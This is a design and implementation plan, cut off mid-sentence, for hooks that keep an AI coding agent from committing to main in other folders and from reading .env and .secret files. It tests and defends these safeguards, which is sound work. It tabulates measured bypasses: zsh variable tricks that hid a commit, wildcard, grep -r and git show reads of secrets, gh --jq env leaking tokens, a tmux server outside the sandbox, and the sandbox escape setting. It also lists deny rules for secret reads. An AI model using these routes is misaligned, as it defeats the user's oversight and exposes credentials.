---
phase: implementation
model_tier: low
branch: feature/git-folder-lookups
---

# git-guard judges the folder a command points at, and secret files cannot be read in any folder

Planned 2026-12-21 at Mark's request. **Part B1 is built and merged (2026-12-25, #136). Part A1 is built
(2026-12-27) and not merged. Nothing else here is built.** Mark typed `gate confirmed` for part A1 on 2026-12-26. For
the other parts no hook, switch or setting changes until Mark types `gate confirmed`. Each part below ships as its own
pull request, in the order B1, A1, B2, B3.

- **Part A (git):** approved by Mark 2026-12-21. This card builds step A1 in the small version he chose on 2026-12-22:
  a very plain line of look-ups and fetches passes in any folder, and everything else keeps today's answer. It also
  refuses the two plainest ways to commit to `main` in another folder, and forced pushes. **`git -C` commits and
  pushes keep asking, as today**. Of Mark's three waiting commands the first passes. The second asks until its folder
  variable stands in quotes. The third, a `-C` push, keeps asking.
- **Part B (secrets):** requested by Mark 2026-12-21: "Claude should never be able to read secret files, in any
  folder". Covers `.env`, `.secret` and `.secrets`, as files or folders, in any project. Reading anything else
  stays allowed.

Not in this card: the `dependency-guard` false alarms (separate plan, not approved yet); any change to `merge-guard`;
retiring `git-guard quiet`; closing the blind spots of the shared lexer (proposed as a task of its own, see "What
could slip through").

**The companion file** `git-guard-folder-checks-and-secret-reads.spec.md` is a record: the larger step A1 that was
planned first, and step A2 (commits, merges and pushes on other branches), which Mark set aside on 2026-12-21.
**Nothing in it is to be built.** Everything needed to build is in this file.

Choices that are Mark's are written in as defaults and listed under "Decisions for Mark at the gate".

## Why

**Part A.** Over 72 hours to 2026-12-21 18:17 EST, `git-guard` stopped sessions and waited for Mark 135 times.
In 134 of them the trigger was `git -C <folder>`; the other named a different global option. The guard does not
look at the folder; it asks (`hooks/git-guard.sh`, Guard 3).

**Part B.** The protection today goes by the text of a command and a short list of names, so other names and
indirect reads get through. The table under "Evidence, Part B" was measured on dummy files.

## Evidence, Part A

Measured 2026-12-22 with a prototype of the rules below: the check itself, and a copy of `git-guard.sh` that calls it.
After rounds 7 and 8 two rules were added (`diff` in A-R2, `$` with `gh` in A-R4); the counts of what passes were taken
again after that.

| Result for the 135 stops | Count |
|---|---|
| Passes without a question | 19 |
| Still asks | 115 |
| Refused | 1: a commit in a folder that has no branch checked out any more |

Of the 116 that do not pass, 65 hold a commit, a push or another change.

- **Mark was told "about 24".** That was the judge's prototype. Five of its 24 ask here: next to the look-up, three
  run `python3` or `npm`, one runs a loop over programs, and one prints `=====` without quotes. The price of letting
  such forms pass is under "Decisions for Mark at the gate".
- **Quotes help.** With the folder variable in quotes, `git -C "$W"` for `git -C $W`, 23 of the 135 would have passed.
  A1.3 puts that into the rules text.
- **Older `-C` commands:** 833 of 3,482 pass, and 1,128 with those quotes. Another 6 would, but their folder is gone today,
  so the `diff` rule of A-R2 finds no repository there. 27 are refused, all commits: 26 in folders
  that have no branch checked out today, 1 in a folder on `main`.
- **Nothing else passes.** On these 3,482 and on 3,000 made-up lines the live guard and the prototype ran side by
  side. No line that asks or is refused today passed without fitting the pattern.

**Tried with real git,** in bash and in zsh, on throwaway repositories. After every line that passed, everything on
disk was compared with before, apart from git's own refresh of its index. The comparison knows nothing about the lists
in this card.

| Test | Tried | Changed something, apart from what `fetch` brings |
|---|---|---|
| Made-up lines full of odd quotes, brackets, variables and hidden commits | 150,000 lines, and 13.4 million short strings of quotes and brackets. 32,946 passed; each ran in both shells | none |
| Made-up lines that hide a command in a variable and read it with any sign behind the name (added after round 6) | 70,000 lines. 13,117 passed; each ran in both shells | none |
| Every listed command with every listed option, before 21 kinds of ending | 99,495 runs | none |
| 102 written lines, among them the attack lines of rounds 5 to 8 | none passes | 67 of them change something when run |

An earlier form of the pattern failed the first test: a single quote inside double quotes hid a commit in `$(...)` from
it. The pattern now has no single quote inside double quotes. Round 6 found a second hole, which the first test had
missed: in zsh, `"$W[X]"` and `$W:s/a/$X/` run a command that stands hidden in a variable. Such lines ask today, passed,
and committed to `main`. The pattern now says what may stand behind a variable, and none of the counts above moved. On
the pattern before that repair, 279 of 5,000 lines of the new kind changed something. The first three rows of the table
were measured on earlier versions of the check, which let more lines pass, not fewer. The check was also
loosened in 29 ways, one at a time. In 27 of them a made-up line then changes something, or a written line then passes.
The other two (`=` for the value of a long option, no `&`) only keep the pattern small. The judge of round 8 found three
more of that kind: any remote name for `fetch`, `>/dev/null` at the start of a step, `NAME=value` before a command.

Today's guard and the prototype, with the session in a feature-branch repository:

| Command | Today | New |
|---|---|---|
| `cd <repo on main> && git commit -m x` | **passes, no question** | refused |
| `git -C <repo on main> commit -m x` | asks, does not block | refused |
| `git -C <feature repo> push --force origin HEAD` | asks, does not block | refused |
| `git push origin +HEAD` | **passes, no question** | refused |
| `git push --force-with-lease --force origin HEAD` | **passes, no question** | refused |
| `cd <repo on main> \|\| exit 1; git commit -m x` | **passes, no question** | refused |
| `cd <repo on main> && git push --force` | blocks | blocks |
| `cd <feature repo> && git commit -m x`, session in a repository on main | blocks | blocks |

What stays open is the table under "What could slip through".

After a `cd`, 16 commands in the 72 hours committed or pushed. In 7 the `cd` starts the line, is the only one and is
written out (one of them with `||` behind it); those the new check follows. Of the 447 commands with `git` and `commit`
or `push` in their text it would refuse two that passed or asked, both in folders that have no branch checked out today.
A line that it judges in another folder takes about 0.2 seconds longer; other lines with a commit or a push about 0.05.

**On the finished code** (96439644, 2026-12-26; every number above is the prototype's): of the 135 stops 19 pass and 1 is
refused, as before. Of the older `-C` commands 808 pass, not 833, mostly because a `$` in a `sed` step now asks, and 27
are refused. Of the 8,105 commands 167 that asked pass and 1 is refused, a `-C` commit in a folder that has no branch
checked out today; the 7,439 lines without the question, a commit or a push keep their answer. Everything that newly
passes reads, prints or fetches. A plain commit or push takes 0.04 to 0.08 seconds longer, one that is judged in another
folder 0.13 to 0.31 (two measurements, by the replay and by the reviewer).

## Requirements, Part A

**A-R1. One pattern; everything else asks.** A line that gets today's `-C` question passes without it only when the
whole line fits the pattern below, and each of its steps is a look-up (A-R2), a fetch (A-R3), a program from A-R4 or a
`NAME=value`. Any other line keeps today's answer. The check runs after the refusals `git-guard` makes today, so it
can never undo one.

- **Between steps:** `;`, `&&`, `||`, `|` or a new line.
- **A word** holds letters a to z in either case, digits and `. _ - + / : , @ %`. A `=`, `~` or `^` may stand only
  right behind a letter or digit. A word may start with `~/`.
- **In single quotes:** anything. **In double quotes:** anything but `'`, `\`, a backtick, or a `$` in another form
  than the next line names.
- **`$`:** only `$NAME`, `$?` and `$(...)`, with or without double quotes around it. Behind `$NAME` and `$?` may stand
  only a space, a tab, a new line, `;`, `|`, `/`, `"`, `)` or the end of the line. In zsh a `[` or a `:` there is an
  instruction: it can set `PATH`, or run a command hidden in a variable (measured). The text inside `$(...)` holds no
  bracket and must pass as a line of its own.
- **`NAME=value`** stands alone as a step. NAME is one capital letter, or a capital letter and then a capital letter
  or digit. So no line sets `PATH`, `HOME`, `IFS` or a `GIT_*` variable.
- **Output** may go to `/dev/null` (`>/dev/null`, `2>/dev/null`, also with a space before the `/`) or be joined
  (`2>&1`), behind a space.

So a line asks when it holds a comment, a `\` outside single quotes, a heredoc, `<`, an output file, `&`, a bracket,
brace or wildcard outside quotes, `if`, a loop, or a variable in front of a command. The contract has the pattern
letter for letter; where the words here and the pattern differ, the pattern counts.

**A-R2. Look-ups.** The step is `git`, then at most one `-C <folder>`, then a command from the table and its words.

- **The folder** is a written path, or exactly `"$NAME"` with the quotes. A bare `$NAME` asks: when it is empty, the
  shell drops it and git takes the next word as the folder. Outside quotes a written path holds no `^` and no `=`, and
  a `~` only at its start: with zsh's `extendedglob` on, `git -C c^x log -q` became a commit (measured; that option is
  off in Claude's shell).
- **No other word** holds a `$` outside single quotes, so nothing can hide in one.
- **Every word that starts with `-` must be on the list, wherever it stands,** also behind `--`. A long option takes
  its value only with `=`, where the table shows one. So it does not matter which option swallows the word behind it.
- **`diff` names nothing outside its folder.** A `diff` with a word that starts with `/` or `~`, or that has `..` as a
  part of a path (`../x`, `a/../../x`), asks. With such a word git can compare two plain folders and print files that
  were never committed (measured), a secret one among them. A range such as `main..HEAD` is not such a word. In a folder
  that is in no repository git does this with any two names. So a `diff` with two or more words that do not start with
  `-` also asks when its `-C` folder is written out and is in no repository, does not exist, or does not start with `/`
  or `~/`. The check looks that up on disk, as for A-R7. Mark chose both on 2026-12-23.
- **No format or sort key checks a signature or prints a remote's address.** A word that starts with `--format=` or
  `--sort=` asks when it holds `%G` (also with a `-`, `+` or space between the two), `signature` or `remotename`. The
  first two start `gpg`, which writes into `~/.gnupg`; the third prints an address that can hold a stored token
  (measured in round 1). Mark chose this on 2026-12-26.
- **No word holds `@{push}`,** in either case and wherever it stands, also in a format. When a branch follows an address
  instead of a remote name, git prints that address, and a token stored in it (measured in round 2 with a made-up one).
  `@{u}` does not, and may pass. Mark, 2026-12-27.

| Command | What may follow; anything else asks |
|---|---|
| `status`, `log`, `diff`, `show`, `rev-parse`, `rev-list`, `ls-files`, `ls-tree`, `cat-file`, `merge-base`, `for-each-ref`, `check-ignore` | any words that do not start with `-`, and these: `-- -<number> -U<number> -e -n -p -q -r -s -t -v -sb --abbrev-ref --all --branch --cached --count --error-unmatch --first-parent --git-common-dir --git-dir --ignored --is-ancestor --left-right --merges --name-only --name-status --no-merges --numstat --oneline --porcelain --quiet --short --show-toplevel --staged --stat --verify`, and with a value `--count= --date= --diff-filter= --format= --short= --since= --sort= --stat= --until= --untracked-files= --word-diff=` |
| `grep` | any words that do not start with `-`, and `--`, `--cached`, `-A<number>`, `-B<number>`, `-C<number>`, and the letters `E F G H I L P c h i l n o q v w e`, alone or joined |
| `hash-object` | file names only |
| `branch` | nothing, or `-a -r -v -vv --all --remotes --show-current --format= --sort=`; or `--list` and patterns; or `--contains`, `--merged` or `--no-merged` with at most one commit. A name behind any other option asks: `git branch -v NAME` creates a branch (measured) |
| `worktree` | `list`, or `list --porcelain` |
| `ls-remote` | `-q --quiet --heads --branches --tags --refs --exit-code`, a plain remote name, then any patterns. Without the name git prints the remote's address with a token stored in it (measured) |
| `config` | `--get` and one key that starts with `core.`, `merge.`, `pull.`, `push.`, `rebase.` or `user.`, in any case. `--list` and a remote's key print stored tokens (measured with a made-up one) |

A plain remote name starts with a letter or digit and holds only letters, digits, `.`, `_` and `-`; a ref name may
also hold `/`.

**A-R3. Fetch.** `fetch`, alone or with `-q --quiet -v --verbose -t --tags --no-tags --all --dry-run`, a
plain remote name and plain ref names. The remote name may be left out. A ref with `:` or `+`, a URL, `--force`,
`--upload-pack` and `--depth` ask: they can move a local branch, run a program or hide history. `-p` and `--prune` ask
too: in a mirror they delete every branch that exists only there (measured by the judge and again by the main session;
Mark, 2026-12-27).

**A-R4. Programs beside a look-up.** `cat cd cut date echo grep head ls pwd readlink stat tail tr wc`, with any words:
none of them has an option that writes a file or starts a program (manual pages; `grep` in Claude's shell tried).
`sed` only as `sed -n <line>p` or `sed -n <line>,<line>p`, then files; no word behind that starts with `-`. `gh` only with
`pr view|list|checks|diff|status`, `run view|list|watch`, `issue view|list` or `repo view`, without `--web` (also
`--web=…`) or a `w` among its joined short options (`-w`, `-cw`): those open a browser. No word of a `gh` or
`sed` step holds a `$` outside single quotes, so nothing can hide there either. No word of a `gh` step holds `env`, in
either case: with `--jq env` or `--jq '$ENV'`, `gh` prints every environment variable, tokens among them (measured with
one made-up variable; Mark, 2026-12-26).

**So a line that passes reads and prints. The one thing it changes on disk is what `fetch` brings,** apart from what
the tools keep for themselves: git's index, which `git status` and `git diff` refresh; the packs that git tidies up
behind a `fetch`, or fetches for a look-up in a partial clone; a stored login that git deletes when the server turns it
down; and the state and cache files of `gh` (measured). None of these touches a branch or a file of the project.

**A-R5. Reading a secret through git is refused.** A look-up naming a Part B secret path (`show <rev>:<path>`,
`cat-file`, `grep`, `diff`) follows Part B: `secret-command-guard` refuses it, and one hook's refusal beats another's
pass. **B1 must be live before or with A1**: `git -C F show HEAD:.env` asks today only because of `-C`, so A1 alone
would open it.

**A-R6. Main-branch fix 1: one `cd` at the start.** When a line starts with `cd <folder>` and then `&&`, `||`, `;` or a
new line, the rest of the line is judged in that folder as well. The check runs `git-guard.sh` again there. If that run
refuses, the line is refused; if not, today's answer stands. The folder is a written path that starts with `/` or
`~/`, quotes allowed. A `..` in it is worked out from the text, as the shell does it. Not followed: a line that holds
another word `cd`, `pushd`, `popd` or `chdir`, and a folder that does not exist or is in no repository. As in the
session's own folder today, a line that first switches away from `main` and then commits is refused too. So is
`cd <main> || git commit`, although that commit would run in the session's folder.

**A-R7. Main-branch fix 2: `-C`.** `git -C <folder> commit` is judged in the folder it names, in the same way, with
`-C <folder>` taken out. The folder is a written path that starts with `/` or `~/`; with any other, today's question
stays. A forced push is refused on every branch, with or without `-C`: `--force`, `-f`, or a ref that starts with `+`.
That holds also when `--force-with-lease` stands beside it, because git then ignores the lease (measured).
`--force-with-lease` alone keeps today's answer: with `-C` it asks.

There is one set of rules, not two: both fixes use the answer of today's guard, with its exemptions for documentation
and the judge ledgers, and its rules for a detached HEAD and a rebase. `git-guard quiet` never clears a refusal. A
documentation commit on `main` that the exemptions allow still asks when it uses `-C`. A heredoc that only writes such
a command into a file is refused too, as today without `-C`.

**A-R8** (changes on other branches, step A2) and **A-R9** (the old list of what asks) are in the companion file.

**A-R10.** `merge-guard` is unchanged. No new bypass variable is added.

### Contract, Part A

`hooks/lib/git_folder_check.py`, run by `git-guard.sh` as a child process, after its Guards 0 to 2 and before quiet
mode is consulted. Input: the text of the command on stdin. Output: one of the first three answers.

| Answer | What `git-guard.sh` does |
|---|---|
| `pass` | on a line with the `-C` question: exit 0 and print nothing, so other hooks still judge the line |
| `same` | goes on as today: quiet mode, then today's question |
| `refuse<TAB><reason>` | exit 2 with the reason, with quiet on or off |
| a crash, another answer, or more than 10 seconds | goes on as today on a line with the `-C` question; on any other line it asks, and says that the check is broken |

- **When it runs:** on a line with the `-C` question, or in which the shared lexer sees a commit or a push. That was
  666 of the 8,105 commands in the 72 hours.
- **The 10 seconds** end the whole check, its runs of the guard included. Claude Code lets a command run when a hook
  passes Claude Code's own limit (600 seconds by default, by its documentation), so the check has to end first. A run
  of the guard that hangs is not waited for; it lives on until it ends by itself.
- **Python runs apart from the folder.** `git-guard.sh` starts every Python call with `-I`, this check too. Without it a
  file such as `types.py` or `json.py` in the folder is loaded instead of Python's own: the guard then let everything
  through, and it ran that file (measured in round 2, on `main` as well). When the first call, which reads the command,
  crashes, the line is refused, as the head of `git-guard.sh` promises. Input that is not JSON, or that it cannot decode,
  counts as empty and passes, as before (measured).
- **Which text a second run gets:** for A-R6 the line behind the opening `cd`; for A-R7 the one step, without
  `-C <folder>`. So a second run never finds a `cd` to follow.

The pattern, as Python regular expressions, matched from left to right. Where nothing matches, the line does not pass.
`set` is a step of its own; `quiet` needs a word before it in the same step.

```python
NAME   = r"[A-Za-z_][A-Za-z0-9_]*"
AFTER  = r"(?=[ \t\n;|/\")]|\Z)"                                # what may stand behind a variable
DOLLAR = r"\$(?:(?:" + NAME + r"|\?)" + AFTER + r"|\([^()]*\))"
SINGLE = r"'[^']*'"
DOUBLE = r'"(?:[^\'"$`\\]|' + DOLLAR + r')*"'
WORD   = r"(?:~/)?(?:[A-Za-z0-9._/:,@%+-]|(?<=[A-Za-z0-9])[=~^]|" + SINGLE + "|" + DOUBLE + "|" + DOLLAR + r")+"
TOKEN  = (r"(?P<space>[ \t]+)|(?P<cut>&&|\|\||[|;\n])"
          r"|(?:(?P<quiet>2?>[ ]?/dev/null|2>&1)|(?P<set>[A-Z][A-Z0-9]?=(?:" + WORD + r")?)|(?P<word>" + WORD + r"))"
          r"(?=[ \t\n;|&]|\Z)")
OPENING_CD = r"\s*cd[ \t]+(" + WORD + r")[ \t]*(?:&&|\|\||;|\n)"   # A-R6; the path holds no $
```

Each new file, in Part B too, stays under 400 lines and has a test file beside it.

| File | What it holds |
|---|---|
| `hooks/lib/git_folder_check.py` (new) | the pattern, the lists of A-R2 to A-R4, the two refusals. The prototype has 215 lines |
| `hooks/git-guard.sh` (547 lines today) | gains only the call and its answers, about 15 lines |

```mermaid
flowchart TD
    R[Refusals made today run first, unchanged] --> A[Line with a -C question, a commit or a push]
    A --> C{Forced push, or commit on main in the folder of the opening cd or of -C?}
    C -->|yes| DENY[Refuse]
    C -->|no| Q{Does the line get the -C question today?}
    Q -->|no| SAME[Answer as today]
    Q -->|yes| D{Does the whole line fit the pattern?}
    D -->|yes| OK[Go through]
    D -->|no| ASK[Quiet mode or today's question]
```

## Evidence, Part B

Measured 2026-12-21 on dummy files in a scratch folder, Claude Code 2.1.354, macOS 27.2.1. "Live" means the read was
really attempted in a session with every hook and rule on. Otherwise the command text was put to
`hooks/lib/classify-secret-command.py`, which shows only what that guard would do.

| Read | `.env` | `.secrets` outside home | `.secret` outside home | `app.secret`, `prod.env` |
|---|---|---|---|---|
| Claude's Read tool (live) | refused | **read** | **read** | **read** |
| `cat file` | refused | refused | **read** (live) | **read** (guard only) |
| `cat < file` | refused (live, by the settings rule) | **read** (live) | **not caught** (guard only) | **not caught** (guard only) |
| `F=file; cat "$F"` | refused (live, by the settings rule) | **not caught** (guard only) | **not caught** (guard only) | **not caught** (guard only) |
| wildcard `cat .e*` | **read** (live) | not tested live | not tested live | not tested live |
| `grep -r` over the folder | **read** (live) | **read** (live) | **read** (live) | **read** (live) |
| a program that opens it (live for `.env`) | **read** | not tested live | not tested live | not tested live |
| `git show HEAD:<file>` | **not caught** (guard only) | not tested | **not caught** (guard only) | not tested |

The settings rules are `Read(...)` denies for `~/.secrets`, `~/.secret` and everything in them, and for `.env`,
`.env/**` and `.env.*` anywhere. So `.secret` is covered only in the home folder by the settings, and not at all by
`secret-command-guard`, whose list has only the plural `.secrets`.

**A Mac-level lock worked.** `sandbox-exec` with a rule refusing reads, renames and hard links of these names
stopped every program, wildcard, variable, redirect, symbolic link, copy, rename and `grep -r` tried on the
dummies. `notes.txt`, `secrets.py`, `app.secret.ts` and `.env.example` stayed readable. It did **not** stop
`git show` of a dummy `.env` already committed to a repository. The first draft missed a rename; the second closed it.
Tried again with the names table below, 26 dummies came out as the table says, upper-case spellings and files inside
listed folders included. When `sandbox-exec` itself could not start (rule file broken or missing, or already inside
another lock), the command did not run. The judge measured two more things the lock does **not** stop: a tmux server
started outside it read a dummy for a command inside it, and `git grep` and `git log -p` printed a committed dummy.

**How often the checks would act.** Of the 8,105 Bash commands Claude ran in the 72 hours, today's rules refuse 29,
and a prototype of the text rules in B-R2, on the shared lexer, would have refused 2 more: Python programs with a path
to `.env` in their text. The rules that need the disk were not replayed. They would look at 342 recursive searches (in
14 the text does not give the folder) and at about 297 commands with a wildcard that could match a listed name (the
judge's rough count). Of the 88 searched folders that still exist, 86 hold at most 50,000 entries, walked at about
133,000 entries a second. How many hold a listed file was not measured.

## The secret names

One list, used by every layer. Case-insensitive. A match on a folder covers everything inside it.

| Matches | Does not match |
|---|---|
| `.env`, `.env.<anything>`, `<name>.env`, `<name>.env.<anything>` (`prod.env.local`) | `.envrc`, `environment.ts` |
| `.secret`, `.secrets`, `.secret.<anything>` (`.secret.example` too), `.secrets.<anything>` | `secrets.py`, `secret-santa.txt`, `app.secret.ts` |
| `<name>.secret`, `<name>.secrets` | `.env.example`, `prod.env.sample` and other `.env` names ending in `.example`, `.sample` or `.template` |

`<name>.env` (such as `prod.env`) is Claude's addition; Mark named `.env` and names ending in `.secret`.
`<name>.env.<anything>` is one too; it also takes in a code file named like `app.env.ts`. The
template exemption applies to `.env` names only, as today, and never inside a `.secret`/`.secrets` folder. The
settings rule already refuses Claude's Read tool on `.env.example`; that is left as it is. The other names
`secret-command-guard` knows today stay on its list.

The settings rules cannot make exceptions. From B1 on they stop the Read tool on the other template names as well,
such as `prod.env.sample`. They may reach further once B3 is on: Claude Code's sandbox adds the `Read` rules to its
own list, so shell commands could lose the template files too. B3.0 tests it.

**What protects the other names.** They are the shell startup files (`~/.zshrc`, `~/.zshenv`, `~/.zprofile`,
`~/.bash_profile`, `~/.terminal_aliases`), `credentials.json`, and credentials under `Application Support`. Only the
check on a command's text protects them. No settings rule, B2 check or lock covers them, so no rule stops Claude's
Read tool there.

## Requirements, Part B

**B-R1 (B1, settings).** Add `Read(//**/…)` deny rules for every name above, files and folders. Existing rules stay.
By the documentation, such a rule also stops the Edit and Write tools on those paths.

**B-R2 (B1, command guard).** `secret-command-guard` uses the shared list and also checks: input redirection targets;
a variable set on the same line; names inside quoted program text; wildcards that match a listed file;
`cd` into a listed folder; `git show|cat-file|grep|diff` naming a listed path; and recursive searches (`grep -r`,
`rg`, `find -exec`) over a folder that holds a listed file. The approval route (`secret-gate override`)
is unchanged; "Decision: full lock" says what it cannot do once B3 is on. The new checks also cover the other names
the guard knows today. Exactly:

| What the command holds | Refused when | Passes |
|---|---|---|
| A file word of any program, `cd` included, and what follows `=`, `@`, `:` or `,` in it (`--env-file=…`, `f=@…`, `<rev>:<path>`); not the value of a filter that leaves files out (below) | a part of the path is a listed name | `cat notes.txt` |
| Input redirection, a variable set on the line, or a `for` list | the target or value is a listed path | `cat < notes.txt` |
| Program text: after `-c` or `-e` of a shell or interpreter, after `eval` or `ssh <host>`, a heredoc fed to one, or a word that holds `$(` or a backtick | a listed name is in it as a quoted string, a shell word, or part of a path with `/` | `python3 -c "print(cfg.secret)"` |
| A wildcard; also a quoted one, because the shared lexer drops the quotes | it is looked up on disk, in the step's folder, and matches a listed file | `cat *` in a folder with no listed file |
| `grep -r`, `rg`, `find -exec`, `git grep` with `--no-index` or `--untracked` | the folder holds a listed file that the command's own filters (`--include`, `--exclude`, `--exclude-dir`, `-g`, `-name`) do not leave out. For `rg` only a `!` glob counts, as said under "The `rg` rule" | `grep -rn --exclude=.env KEY proj` |

**How B1 reads a command.** With the shared lexer, as today's guard does; it has no reader of its own. First the body
of every heredoc is taken out of the text: the lines behind `<<MARK` up to a line that is just `MARK`. A body counts
as program text when a shell or an interpreter stands on the line, and as prose otherwise. After that the lexer cannot
read 1 of the 8,105 commands of the 72 hours; with the bodies left in, it is 128.

| What cannot be read | What B1 does |
|---|---|
| The whole command: the lexer finds no words in it | reads all of it as program text (third row above); looks up no wildcard and no folder. Today's ten patterns find nothing in such a command, as today |
| The folder of a wildcard or a search, or what a filter leaves out | the limits below |
| Single steps that the lexer misses or reads as text | nothing: today's patterns miss them too. Listed under "What could slip through" |

**Search filters.** The value of a filter that leaves files out is not a file word: `--exclude=…`, `--exclude-dir=…`,
`-g '!…'`, a Grep `glob` that starts with `!`, a git path that starts with `:!`, and `-name` after `-not` or `!` in
`find`. The value of a filter that picks files is one, so `--include=.env`, `-g .env` and `-name '*.secret'` are
refused: they ask for that very file. Today's ten patterns run first and know no filters, so a bare listed name that
is a word of its own stays refused, also in a filter (`--exclude-dir .secrets`, `-not -name .env`). The message then
says to join it with `=` or to add a `*`.

**A filter counts only for what it really leaves out.** `--exclude=.env` leaves out a file of exactly that name. It
does not leave out the files inside a folder called `.env`, nor a file called `.ENV`; `--exclude-dir` leaves out only
folders, and `find -not -name` neither the files inside a folder nor another letter case (measured with neutral
names). So the search over that folder is still refused. In every filter, the Grep tool's `glob` included, a pattern that
holds `{`, `[`, `\`, a comma or a space, or that ends in `/`, is not clear from the text, and the search is refused. With
a `/` in it, a pattern that picks files is compared by the part behind the last `/` (`**/*.ts`), and one that leaves
files out does not count. Nor does a filter behind `--`, or any filter of a `find` that holds `-o`, `-or` or a comma.
For `grep`, a pattern that starts with `!` is not clear either, nor is `--include` next to `--exclude`: the two `grep`s on
this Mac answer them differently (measured). None of the 348 recursive searches in the 72 hours held an unclear filter.

**The `rg` rule (Mark, 2026-12-23).** `rg` skips names that start with a dot, but many options bring them back: `--hidden`,
`-uu`, a glob, a file type such as `-t json`. A list of them was wrong in two rounds, so there is none: such names count as
read, as for `grep -r`. A file counts as left out only by a glob written `-g '!…'`, `--glob '!…'` or `--glob='!…'`, without
a `/` in it, and only when no other filter stands in the step: no other glob, no `--iglob`,
`--glob-case-insensitive`, `--type…`, `--ignore-file`, and no short options that hold a `g`, `t` or `T` (`-tpy`, `-ng`).
The price is a search such as `rg -g '*.py' KEY proj`, refused although it would not read the file. Claude ran one
`rg` in the 72 hours, without a glob. After round 9, 80 written and 20,000 random searches ran with Claude's own `rg`
and `grep` and the Mac's `grep` on neutral names: none that printed the file passes. The
rule is for the command; in the Grep tool a `glob` that picks files still counts, as said above.

**Writing about secrets stays possible.** A listed name is not a file word in a commit message, a pull request or
issue title or body, `echo` or `printf` text, a search pattern, a `sed`, `awk` or `jq` script, or a heredoc that is
only written to a file. What today's guard already refuses, such as `grep .env README.md`, stays refused.

**Limits of the folder search.** It reads names and never opens a file. A wildcard in a
folder of a search is first filled in on disk, and every folder it matches counts (`grep -rn KEY projects/*`). A word
counts as the folder of a search only when it is there on disk; when none is, the search is taken to read the current
folder. The current folder is searched as well when an option has its value as a separate word (`-A 3`, `-g '*.py'`),
because that value can look like a folder; `-e`, `-f` and `-g '!…'` are known and do not count here. A relative path is taken from the folder
Claude Code reports, which can be one `cd` behind. The search stops at 50,000 entries or 2 seconds for the whole line,
however many searches and wildcards it holds. Past that, or when the folder or the effect of a filter is not clear
from the text, the search is refused, and the message says how to go on: name a smaller folder or add an exclude.
When the text does not give the folder of a wildcard, it is refused only if it starts with a dot or holds `env` or
`secret`. B3.1 takes the folder search out of the command check again: the lock then refuses the listed file alone and
lets the rest of the search run. B2's `Grep` check keeps it, so `hooks/lib/secret_folder_search.py` stays. By Claude
Code's documentation the sandbox does not limit the built-in file tools, and the fallback covers only shell commands.

**B-R3 (B2, other tools).** A new check before every non-Bash tool (including MCP tools, sending files and publishing
files) refuses an input whose path fields name a listed file. It reads path fields, not prose, so writing about
`.env` stays possible. The contract below lists the fields. A path is checked as given and after following links. A
command field, such as `Monitor`'s, gets the B-R2 check.

**B-R4 (B3, Mac-level lock).** Shell commands Claude starts cannot open, rename or hard-link a listed file, whatever
program they start to do it, including apps Claude starts (decision below). A program that was already running outside
the lock is not covered; see "What could slip through".

- **First choice:** Claude Code's own sandbox with `sandbox.filesystem.denyRead`. Its documentation says the rule
  covers every subprocess, accepts `**` on macOS, and takes in `Read` deny rules; it also limits writes and network by
  default. It also says that `Monitor` commands and subagents are covered, and that the sandbox is not a security
  boundary. Four more settings belong to the lock: `sandbox.enabled` true, `sandbox.failIfUnavailable` true,
  `sandbox.excludedCommands` empty, and `sandbox.allowUnsandboxedCommands` false. That last one is true by default,
  and then Claude can rerun a command outside the sandbox (`dangerouslyDisableSandbox`), in bypass mode with no
  question.
- **Fallback:** a hook that runs the command through `sandbox-exec`, which its own manual page marks DEPRECATED.

Task B3.0 measures both and reports. **Mark then chooses the lock.** It has no contract yet: its files, how a command
is wrapped, its switch rule, its tests. Writing that is planning work. So the card goes back to `planning`, Mark
settles the contract here, both judges read it, and B3.1 starts only after a new `gate confirmed`.

**B-R5.** Reading any other file or folder stays allowed. B3 is dropped or reworked, not forced, if it breaks
ordinary work. Whether to drop or rework it is Mark's decision, after B3.0 reports.

**B-R6.** If the Mac-level lock cannot start, the command is refused with a clear message, not run without it.
Claude Code's sandbox can promise that (`failIfUnavailable`, by its documentation). The fallback cannot promise all of
it. A lock that fails to start does stop the command (measured), but a hook that does not run stops nothing: if it is
switched off, crashes or times out, or its launcher is missing, the command runs without the lock (ADR 0057 and Claude
Code's documentation). B3.0's report repeats this.

### Contract, Part B

**The list** is `hooks/lib/secret_names.py`, standard library only. Each pattern is matched against one part of a
path, in any case; `*` stops at `/`. In a command's text (`in_text=True`) it also stops at a space, so that prose such
as "load prod.env" does not match. A listed name with a space in it is then missed there (`cat "my keys.secret"`)
until B3 is on.

```python
ENV_NAMES = (".env", ".env.*", "*.env", "*.env.*")
SECRET_NAMES = (".secret", ".secrets", ".secret.*", ".secrets.*", "*.secret", "*.secrets")
ENV_TEMPLATE_ENDINGS = (".example", ".sample", ".template")  # exempt, for ENV_NAMES only
def is_listed(path, in_text=False): ...   # True when any part of the path matches; in_text: "*" also stops at a space
def settings_rules(): ...    # for each name: Read(//**/<name>) and Read(//**/<name>/**)
```

**Kept in step by a test.** `hooks/lib/secret_names.test.py` fails when `settings.json` lacks a rule that
`settings_rules()` gives. B3.1 adds the lock's own list to the same test. Nothing rewrites a file by itself.

**Command check (B1).** `hooks/lib/classify-secret-command.py` keeps its two arguments, its exit codes and today's ten
patterns, and adds B-R2. It gets a third argument, the folder Claude Code reports (`cwd` in the hook payload). Two new
files do the work: `hooks/lib/secret_reads.py` finds the file words with the shared lexer, and
`hooks/lib/secret_folder_search.py` looks up wildcards and searches. B2 uses both for a command field.

**Path check (B2).** `hooks/secret-path-guard.sh` starts `hooks/lib/secret_path_check.py`. It is registered through
the launcher for every tool (matcher `*`), with switch rule `timer`, and returns at once for `Bash`. It also returns
at once for Claude Code's own tools that take no path or command field, such as `AskUserQuestion`. The start script
holds that list, so a broken check never refuses them. Input: the hook payload on stdin (`tool_name`, `tool_input`,
`cwd`). Output: exit 0 and no text, or exit 2 and one line on stderr that names the tool and the field.

| Tool | Read as a path | Read as a command |
|---|---|---|
| `Read`, `Edit`, `Write` | `file_path` | |
| `NotebookEdit`; `LSP` | `notebook_path`; `filePath` | |
| `Grep` | `path`, and `glob` unless it starts with `!`; a folder gets the folder search of B-R2. No `path` means the reported folder | |
| `Monitor`, `PowerShell` | | `command` |
| Any other tool, MCP included, at any depth of its input | keys that end in `path`, `paths`, `file`, `files`, `filename`, `uri`, `dir`, `directory` or `folder` (case, `_` and `-` ignored); `url` when it starts with `file:` | `command`, `cmd`; `args` and `arguments` only when they are a list, whose items are then file words, and the item after `-c` or `-e` is program text (third row of the B-R2 table) |

A command field is read as shell. Text that cannot be split as shell is checked as program text (third row of the B-R2
